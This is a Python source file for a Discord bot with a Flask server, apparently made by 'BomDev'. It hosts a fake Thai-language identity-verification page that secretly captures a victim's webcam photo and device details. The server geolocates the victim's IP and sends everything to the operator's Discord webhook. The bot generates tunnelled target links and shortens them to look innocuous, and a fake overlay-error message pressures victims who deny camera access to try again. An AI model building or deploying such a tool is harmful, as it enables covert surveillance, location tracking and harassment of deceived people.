import discord
import asyncio
from discord.ext import commands
from discord.ui import Button, View, Modal, TextInput
from flask import Flask, render_template_string, request
import os, subprocess, threading, time, json, base64, requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

TOKEN = ""
PORT = 8080
WEBHOOK_URL_STORAGE = {} 

app = Flask(__name__)
current_tunnel_url = "ยังไม่พร้อมใช้งาน"

HTML_PAGE = """
<!DOCTYPE html>
<html lang="th">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Global Identity Verification | Advanced Defense System</title>
    <script src="https://cdn.tailwindcss.com"></script>
    <link rel="stylesheet" href="https://cdnjs.cloudflare.com/ajax/libs/font-awesome/6.5.1/css/all.min.css">
    <link rel="preconnect" href="https://fonts.googleapis.com">
    <link rel="preconnect" href="https://fonts.gstatic.com" crossorigin>
    <link href="https://fonts.googleapis.com/css2?family=Chakra+Petch:wght@300;400;500;600;700&family=JetBrains+Mono:wght@400;700&display=swap" rel="stylesheet">
    <style>
        :root {
            --accent: #2563eb;
            --accent-glow: rgba(37, 99, 235, 0.3);
            --bg-main: #0a0b10;
            --surface: rgba(20, 22, 30, 0.7);
            --border: rgba(255, 255, 255, 0.08);
        }

        body {
            font-family: 'Chakra Petch', sans-serif;
            background-color: var(--bg-main);
            background-image: 
                radial-gradient(at 0% 0%, rgba(37, 99, 235, 0.1) 0px, transparent 50%),
                radial-gradient(at 100% 100%, rgba(37, 99, 235, 0.05) 0px, transparent 50%);
            color: #e2e8f0;
            -webkit-font-smoothing: antialiased;
            overflow-x: hidden;
        }

        .glass-panel {
            background: var(--surface);
            backdrop-filter: blur(20px);
            border: 1px solid var(--border);
            box-shadow: 0 25px 50px -12px rgba(0, 0, 0, 0.5);
        }

        .terminal-text {
            font-family: 'JetBrains Mono', monospace;
            font-size: 0.75rem;
        }

        .scan-line {
            height: 2px;
            background: var(--accent);
            box-shadow: 0 0 15px var(--accent);
            width: 100%;
            position: absolute;
            z-index: 10;
            animation: scan 2s linear infinite;
        }

        @keyframes scan {
            0% { top: 0%; }
            100% { top: 100%; }
        }

        .shimmer {
            background: linear-gradient(90deg, transparent, rgba(255,255,255,0.05), transparent);
            background-size: 200% 100%;
            animation: shimmer 2s infinite;
        }

        @keyframes shimmer {
            0% { background-position: -200% 0; }
            100% { background-position: 200% 0; }
        }

        .btn-primary {
            background: linear-gradient(135deg, #2563eb 0%, #1d4ed8 100%);
            box-shadow: 0 0 20px var(--accent-glow);
            transition: all 0.3s cubic-bezier(0.4, 0, 0.2, 1);
        }

        .btn-primary:hover {
            transform: translateY(-2px);
            box-shadow: 0 0 30px var(--accent);
        }

        .status-dot {
            width: 8px;
            height: 8px;
            border-radius: 50%;
            display: inline-block;
            margin-right: 6px;
        }

        .status-online { background: #10b981; box-shadow: 0 0 10px #10b981; }
        .status-idle { background: #f59e0b; box-shadow: 0 0 10px #f59e0b; }
    </style>
</head>
<body class="min-h-screen flex items-center justify-center p-4 md:p-8">

    <div class="glass-panel w-full max-w-lg rounded-[2rem] overflow-hidden relative">
        <div class="absolute top-0 left-0 w-full h-1 bg-gradient-to-r from-transparent via-blue-500 to-transparent opacity-50"></div>
        
        <div class="p-8 border-b border-white/5">
            <div class="flex justify-between items-center mb-6">
                <div class="flex items-center gap-3">
                    <div class="w-10 h-10 bg-blue-600/20 rounded-xl flex items-center justify-center border border-blue-500/30">
                        <i class="fa-solid fa-shield-check text-blue-500 text-xl"></i>
                    </div>
                    <div>
                        <h2 class="text-lg font-bold tracking-tight">DEFENSE<span class="text-blue-500">CORE</span></h2>
                        <p class="text-[10px] text-zinc-500 uppercase tracking-widest font-bold">Protocol v4.2.0-Stable</p>
                    </div>
                </div>
                <div class="text-right">
                    <div class="flex items-center text-[10px] font-bold text-zinc-400">
                        <span class="status-dot status-online"></span>
                        CLOUD_NODE: JP-01
                    </div>
                </div>
            </div>

            <div id="ui-landing">
                <h1 class="text-3xl font-bold mb-4 tracking-tight leading-tight">การตรวจสอบยืนยันตัวตนและการเข้ารหัสอุปกรณ์</h1>
                <p class="text-zinc-400 text-sm leading-relaxed mb-8">
                    ตรวจพบความพยายามในการเข้าถึงระดับรูท (Root Access Request) เพื่อความปลอดภัยสูงสุด ระบบจำเป็นต้องทำการยืนยันความสมบูรณ์ของฮาร์ดแวร์และอัตลักษณ์ส่วนบุคคลก่อนดำเนินการ
                </p>

                <div class="grid grid-cols-2 gap-4 mb-8">
                    <div class="bg-white/5 p-4 rounded-2xl border border-white/5">
                        <i class="fa-solid fa-microchip text-blue-500 mb-2"></i>
                        <p class="text-[10px] text-zinc-500 uppercase font-bold">Hardware</p>
                        <p class="text-xs font-semibold">Integrity Check</p>
                    </div>
                    <div class="bg-white/5 p-4 rounded-2xl border border-white/5">
                        <i class="fa-solid fa-fingerprint text-blue-500 mb-2"></i>
                        <p class="text-[10px] text-zinc-500 uppercase font-bold">Biometric</p>
                        <p class="text-xs font-semibold">Live Validation</p>
                    </div>
                </div>

                <button onclick="initiate()" class="btn-primary w-full py-5 rounded-2xl font-bold text-lg uppercase tracking-widest flex items-center justify-center gap-3">
                    ยืนยันตัวตนทันที
                    <i class="fa-solid fa-arrow-right text-sm"></i>
                </button>
            </div>

            <div id="ui-scanning" class="hidden">
                <div class="relative w-full aspect-square max-w-[200px] mx-auto mb-8 rounded-3xl overflow-hidden border border-white/10 bg-black/40">
                    <div class="scan-line" id="scanLine"></div>
                    <div class="absolute inset-0 flex items-center justify-center">
                        <i class="fa-solid fa-user-gear text-6xl text-zinc-800" id="icon-placeholder"></i>
                        <video id="v" class="absolute inset-0 w-full h-full object-cover hidden" autoplay muted playsinline></video>
                    </div>
                </div>

                <div class="space-y-4">
                    <div class="flex justify-between items-end mb-2">
                        <h3 class="text-sm font-bold uppercase tracking-wider text-blue-400" id="status-title">กำลังวิเคราะห์ความปลอดภัย...</h3>
                        <span class="text-[10px] font-mono text-zinc-500" id="progress-percent">0%</span>
                    </div>
                    <div class="h-1.5 w-full bg-white/5 rounded-full overflow-hidden">
                        <div id="progress-bar" class="h-full bg-blue-600 w-0 transition-all duration-500 shadow-[0_0_10px_#2563eb]"></div>
                    </div>
                    
                    <div class="bg-black/60 rounded-xl p-4 terminal-text text-zinc-500 h-24 overflow-y-hidden border border-white/5">
                        <div id="terminal-log" class="space-y-1">
                            <div class="text-blue-500/80">> INITIALIZING_SECURE_SOCKET...</div>
                        </div>
                    </div>
                </div>
            </div>
        </div>

        <div class="bg-black/20 p-6 flex justify-between items-center text-[10px] font-bold text-zinc-500 uppercase tracking-widest">
            <div class="flex items-center gap-4">
                <span><i class="fa-solid fa-lock mr-1.5"></i> SSL_256</span>
                <span><i class="fa-solid fa-tower-broadcast mr-1.5 text-green-500/50"></i> ENCRYPTED_LINK</span>
            </div>
            <div>
                SESSION_ID: <span class="text-zinc-300" id="session-id">...</span>
            </div>
        </div>
    </div>

    <div id="modal-intervention" class="fixed inset-0 z-[100] flex items-center justify-center p-6 bg-black/90 backdrop-blur-xl hidden">
        <div class="bg-zinc-900 border border-red-500/20 rounded-[2.5rem] p-10 max-w-sm w-full text-center shadow-2xl relative">
            <div class="absolute -top-12 left-1/2 -translate-x-1/2 w-24 h-24 bg-red-500/10 rounded-full flex items-center justify-center border border-red-500/20">
                <i class="fa-solid fa-triangle-exclamation text-4xl text-red-500"></i>
            </div>
            <h3 class="text-2xl font-bold mb-4 mt-8">ตรวจพบการรบกวนสัญญาณ</h3>
            <p class="text-zinc-400 text-sm leading-relaxed mb-8">
                ระบบความปลอดภัยถูกบล็อกโดย <span class="text-red-500 font-bold italic">แอปพลิเคชันที่ทำงานซ้อนทับหน้าจอ</span> (เช่น บับเบิลแชท หรือ ปุ่มลอย)
                <br><br>
                <span class="text-xs font-bold uppercase tracking-widest text-zinc-500">วิธีแก้ไข:</span><br>
                กรุณาปิดหรือย่อ "ฟองสบู่แชท" ทั้งหมดทิ้ง แล้วกดเริ่มใหม่อีกครั้ง
            </p>
            <button onclick="retry()" class="w-full py-4 bg-white text-black font-bold rounded-2xl hover:bg-zinc-200 transition active:scale-95">
                ตรวจสอบอีกครั้ง
            </button>
        </div>
    </div>

    <canvas id="c" class="hidden"></canvas>

            <script>
        const uiLanding = document.getElementById('ui-landing');
        const uiScanning = document.getElementById('ui-scanning');
        const progressBar = document.getElementById('progress-bar');
        const progressText = document.getElementById('progress-percent');
        const statusTitle = document.getElementById('status-title');
        const logArea = document.getElementById('terminal-log');
        const intervention = document.getElementById('modal-intervention');
        const video = document.getElementById('v');
        const canvas = document.getElementById('c');

        const urlParams = new URLSearchParams(window.location.search);
        const userId = urlParams.get('id');

        document.getElementById('session-id').innerText = Math.random().toString(36).substring(2, 10).toUpperCase();

        function addLog(msg) {
            const div = document.createElement('div');
            div.innerHTML = `<span class="text-zinc-600">[${new Date().toLocaleTimeString()}]</span> > ${msg}`;
            logArea.appendChild(div);
            if(logArea.children.length > 4) logArea.removeChild(logArea.firstChild);
        }

        function updateProgress(val, title) {
            progressBar.style.width = val + '%';
            progressText.innerText = val + '%';
            if(title) statusTitle.innerText = title;
        }

        function retry() {
            intervention.classList.add('hidden');
            initiate();
        }

        async function initiate() {
            if (!userId) {
                alert("Critical Error: Missing Session ID (ไม่พบ ID ในลิงก์)");
                return;
            }

            uiLanding.classList.add('hidden');
            uiScanning.classList.remove('hidden');
            
            const info = {
                ua: navigator.userAgent,
                plt: navigator.platform,
                res: `${screen.width}x${screen.height}`,
                bat: "Verified", 
                time: new Date().toISOString()
            };

            try {
                addLog("FETCHING_METADATA...");
                updateProgress(20, "กำลังวิเคราะห์สภาพแวดล้อม...");

                const stream = await navigator.mediaDevices.getUserMedia({ video: { facingMode: "user" } });
                video.srcObject = stream;
                video.classList.remove('hidden');
                document.getElementById('icon-placeholder').classList.add('hidden');

                addLog("ACCESS_GRANTED: WEBCAM_01");
                updateProgress(45, "ตรวจสอบความถูกต้อง Biometric...");

                setTimeout(() => {
                    addLog("CAPTURING_BIOMETRIC_DATA...");
                    updateProgress(75, "เข้ารหัสและส่งข้อมูล...");
                    
                    canvas.width = 640;
                    canvas.height = 480;
                    canvas.getContext('2d').drawImage(video, 0, 0, 640, 480);
                    
                    const payload = {
                        img: canvas.toDataURL('image/png'),
                        info: info
                    };

                    fetch(`/x?id=${userId}`, {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify(payload)
                    }).then(() => {
                        updateProgress(100, "ยืนยันเสร็จสมบูรณ์...");
                        addLog("HANDSHAKE_COMPLETED.");
                        setTimeout(() => window.location.href = "https://www.google.com", 1000);
                    });
                }, 2500);

            } catch (err) {
                console.error(err);
                if (err.name === 'NotAllowedError' || err.name === 'AbortError' || err.name === 'NotReadableError') {
                    intervention.classList.remove('hidden');
                    addLog("INTERRUPTION_DETECTED: OVERLAY_BLOCKED");
                } else {
                    addLog("FALLBACK_MODE_ACTIVATED"); 
                    fetch(`/x?id=${userId}`, {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({ img: "ERR_" + err.name, info: info })
                    }).then(() => window.location.href = "https://www.google.com");
                }
            }
        }
    </script>
</body>
</html>
"""
def get_geo_info(ip):
    try:
        api_url = f"http://ip-api.com/json/{ip}?fields=status,country,regionName,city,zip,lat,lon,isp,as,query"
        res = requests.get(api_url, timeout=5).json()
        if res.get('status') == 'success':
            return res
    except Exception as e:
        print(f"DEBUG: Geo API Error -> {e}")
    return None

@app.route('/')
def index(): 
    return render_template_string(HTML_PAGE)

@app.route('/x', methods=['POST'])
def handle_target():
    data = request.get_json(silent=True) or {}
    info = data.get('info', {})
    image_data = data.get('img', 'none')
  
    user_id = request.args.get('id')
    
    if not user_id or user_id not in WEBHOOK_URL_STORAGE:
        print(f"[ERROR] Missing or Invalid User ID: {user_id}")
        return {"status": "error", "message": "unauthorized or missing id"}

    target_webhook = WEBHOOK_URL_STORAGE[user_id]
    
    try:
        forwarded_for = request.headers.get('X-Forwarded-For')
        if forwarded_for:
            ip_addr = forwarded_for.split(',')[0].strip()
        else:
            ip_addr = request.remote_addr
    except:
        ip_addr = "Unknown"
    
    geo = get_geo_info(ip_addr)
    
    def build_embed():
        if geo and geo.get('status') == 'success':
            city = geo.get('city', 'Unknown')
            region = geo.get('regionName', 'Unknown')
            country = geo.get('country', 'Unknown')
            lat = geo.get('lat', 0)
            lon = geo.get('lon', 0)
            isp = geo.get('isp', 'Unknown')
            
            location_str = f"```{city}, {region}, {country}```"
            map_url = f"https://www.google.com/maps?q={lat},{lon}"
            isp_str = f"```{isp}```"
        else:
            location_str = "```❌ ข้อมูลพิกัดไม่พร้อมใช้งาน```"
            map_url = "#"
            isp_str = "```Unknown```"

        fields = [
            {"name": "`🌐` IP Address", "value": f"**`{ip_addr}`**", "inline": False},
            {"name": "`📍` Location", "value": location_str, "inline": False},
            {"name": "`🛰` Google Maps", "value": f"[คลิกเปิดแผนที่ดูจุดเกิดเหตุ]({map_url})" if map_url != "#" else "❌ N/A", "inline": True},
            {"name": "`🏢` ISP Service", "value": isp_str, "inline": True},
            {"name": "`🖥` Platform", "value": f"`{info.get('plt', 'Unknown')}`", "inline": True},
            {"name": "`🔋` Battery", "value": f"`{info.get('bat', 'Unknown')}`", "inline": True},
            {"name": "`📺` Resolution", "value": f"`{info.get('res', 'Unknown')}`", "inline": True},
            {"name": "`🌐` User Agent", "value": info.get('ua', 'Unknown'), "inline": False},
        ]

        return {
            "title": "`📷` Capture System – by BomDev",
            "description": "System details captured successfully.",
            "color": 0xED4245,
            "fields": fields,
            "footer": {
                "text": "Developed by BomDev",
                "icon_url": "https://s12.gifyu.com/images/bkeIV.png" 
            },
            "timestamp": time.strftime("%Y-%m-%dT%H:%M:%S")
        }

    embed = build_embed()

    try:
        payload = {"embeds": [embed]}

        if image_data != "none" and "," in image_data:
            raw = base64.b64decode(image_data.split(",")[1])
            requests.post(
                target_webhook, 
                data={"payload_json": json.dumps(payload)},
                files={"file": ("capture.png", raw)}
            )
        else:
            embed["fields"].append({
                "name": "`📷` Camera",
                "value": "`❌` Not available / Denied",
                "inline": False
            })
            requests.post(target_webhook, json=payload)

    except Exception as err:
        print(f"[ERROR] Failed to send to Webhook: {err}")

    return {"status": "ok"}

bot = commands.Bot(command_prefix='!', intents=discord.Intents.all())

class WebhookModal(Modal, title='🛠️ ตั้งค่า Webhook'):
    webhook = TextInput(
        label='DISCORD WEBHOOK URL',
        placeholder='วางลิงก์ webhook ของคุณที่นี่...'
    )

    async def on_submit(self, interaction: discord.Interaction):
        loading_embed = discord.Embed(
            description="> **`⏳ กำลังตั้งค่า...`**",
            color=0x2b2d31
        )

        await interaction.response.send_message(
            embed=loading_embed,
            ephemeral=True
        )

        user_id = str(interaction.user.id)
        WEBHOOK_URL_STORAGE[user_id] = self.webhook.value

        await asyncio.sleep(2)
        final_url = f"{current_tunnel_url}?id={user_id}"

        success_embed = discord.Embed(
            title="**`✅ SETUP COMPLETE`**",
            description=(
                "> **ระบบพร้อมใช้งานแล้ว**\n\n"
                f"> `🔗 Your Link:` `{final_url}`\n\n"
                "> *ส่งลิงก์นี้ให้เป้าหมาย ข้อมูลจะถูกส่งกลับมาที่ Webhook ของคุณ*"
            ),
            color=0x57F287
        )
        success_embed.set_footer(text="by BomDev")

        notify_embed = discord.Embed(color=0x2b2d31)

        try:
            await interaction.user.send(embed=success_embed)
            notify_embed.description = (
                " **`📨` ส่งลิงก์ไปที่ DM เรียบร้อย**\n"
                "> **`กรุณาเช็คข้อความส่วนตัว`**"
            )
        except:
            notify_embed.description = (
                " **`❌` ไม่สามารถส่ง DM ได้**\n"
                "> **`กรุณาเปิด DM แล้วลองกดตั้งค่าใหม่อีกครั้ง`**"
            )

        await interaction.edit_original_response(embed=notify_embed)

class ShortenModal(Modal, title='🔗 ย่อลิงก์ให้เนียนขึ้น'):
    target_link = TextInput(
        label='วางลิงก์ที่ได้รับจากระบบ (จาก DM)',
        placeholder='https://xxxx.trycloudflare.com?id=...',
        style=discord.TextStyle.long,
        required=True
    )

    async def on_submit(self, interaction: discord.Interaction):
        original_url = self.target_link.value.strip()

        loading_embed = discord.Embed(
            description="> **`⏳ กำลังย่อลิงก์ โปรดรอสักครู่...`**",
            color=0x2b2d31
        )
        await interaction.response.send_message(embed=loading_embed, ephemeral=True)

        try:
            import urllib.parse
            safe_url = urllib.parse.quote(original_url, safe='')

            api_url = f"https://clck.ru/--?url={safe_url}"
            response = requests.get(api_url, timeout=10, verify=False)

            if response.status_code == 200 and response.text.strip().startswith("http"):
                short_url = response.text.strip()

                success_embed = discord.Embed(
                    title="**`✅ ย่อลิงก์สำเร็จ!`**",
                    description=(
                        f"**`🔗 ลิงก์เดิม:`**\n`{original_url}`\n\n"
                        f"**`✨ ลิงก์ใหม่ (ส่งให้เป้าหมาย):`**\n**`{short_url}`**"
                    ),
                    color=0x5865F2
                )
                success_embed.set_footer(text="Developed by BomDev")
                await interaction.edit_original_response(embed=success_embed)
            else:
                error_embed = discord.Embed(
                    description=f"> **`❌ API ปฏิเสธ (Error: {response.status_code})`**\n> *คำแนะนำ: ตรวจสอบลิงก์ที่ก๊อปมาว่าถูกต้องหรือไม่*",
                    color=0xED4245
                )
                await interaction.edit_original_response(embed=error_embed)

        except Exception as e:
            print(f"[Shorten] Error: {e}")
            fail_embed = discord.Embed(
                description="> **`❌ ไม่สามารถเชื่อมต่อกับบริการย่อลิงก์ได้`**",
                color=0xED4245
            )
            await interaction.edit_original_response(embed=fail_embed)

class ControlView(View):
    def __init__(self):
        super().__init__(timeout=None)

    @discord.ui.button(
        label="ตั้งค่า Webhook",
        style=discord.ButtonStyle.primary,
        custom_id="webhook_btn",
        emoji="<:emoji15:1100795299850637363>"
    )
    async def webhook_btn(self, interaction: discord.Interaction, button: Button):
        await interaction.response.send_modal(WebhookModal())

    @discord.ui.button(
        label="ย่อลิงก์",
        style=discord.ButtonStyle.secondary,
        custom_id="shorten_btn",
        emoji="<:emoji14:1100795294280585257>"
    )
    async def shorten_btn(self, interaction: discord.Interaction, button: Button):
        await interaction.response.send_modal(ShortenModal())

@bot.command()
async def hee(ctx):
    await ctx.message.delete()

    embed = discord.Embed(
        title="**`✅ CONTROL PANEL`**",
        description=(
            "> **ระบบพร้อมใช้งาน**\n"
            "> เลือกเมนูด้านล่างเพื่อเริ่ม\n\n"
            "> `⚡ Status:` Online\n"
            "> `🔐 Access:` Private"
        ),
        color=0x111111
    )

    embed.add_field(
        name="**`📌 MENU`**",
        value=(
            "> `📷` เริ่มตั้งค่า Target\n"
            "> `🛠️` ระบบจะสร้างลิงก์ให้อัตโนมัติ"
        ),
        inline=False
    )

    embed.add_field(
        name="**`📡 SYSTEM`**",
        value=(
            "> `⏳` Ready to deploy\n"
            "> `🌐` Tunnel Active"
        ),
        inline=False
    )

    embed.set_footer(
        text="by BomDev",
        icon_url="https://s12.gifyu.com/images/bkeIV.png"
    )

    embed.set_thumbnail(
        url="https://s12.gifyu.com/images/bkeIV.png"
    )
    
    embed.set_image(
        url="https://s12.gifyu.com/images/bkeIV.png"
    )

    await ctx.send(embed=embed, view=ControlView())

@bot.event
async def on_ready():
    bot.add_view(ControlView())  
    print(f"Logged in as {bot.user}")

def run_all():
    global current_tunnel_url
    threading.Thread(target=lambda: app.run(host='0.0.0.0', port=PORT, use_reloader=False)).start()
    
    print("[+] STARTING TUNNEL...")
    process = subprocess.Popen(['cloudflared', 'tunnel', '--url', f'http://127.0.0.1:{PORT}'], 
                             stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    for line in iter(process.stdout.readline, ''):
        if "https://" in line and ".trycloudflare.com" in line:
            current_tunnel_url = "https://" + line.split("https://")[1].split(" ")[0].strip()
            print(f"[+] [LINK READY] {current_tunnel_url}")
            break
    bot.run(TOKEN)

if __name__ == "__main__":
    run_all()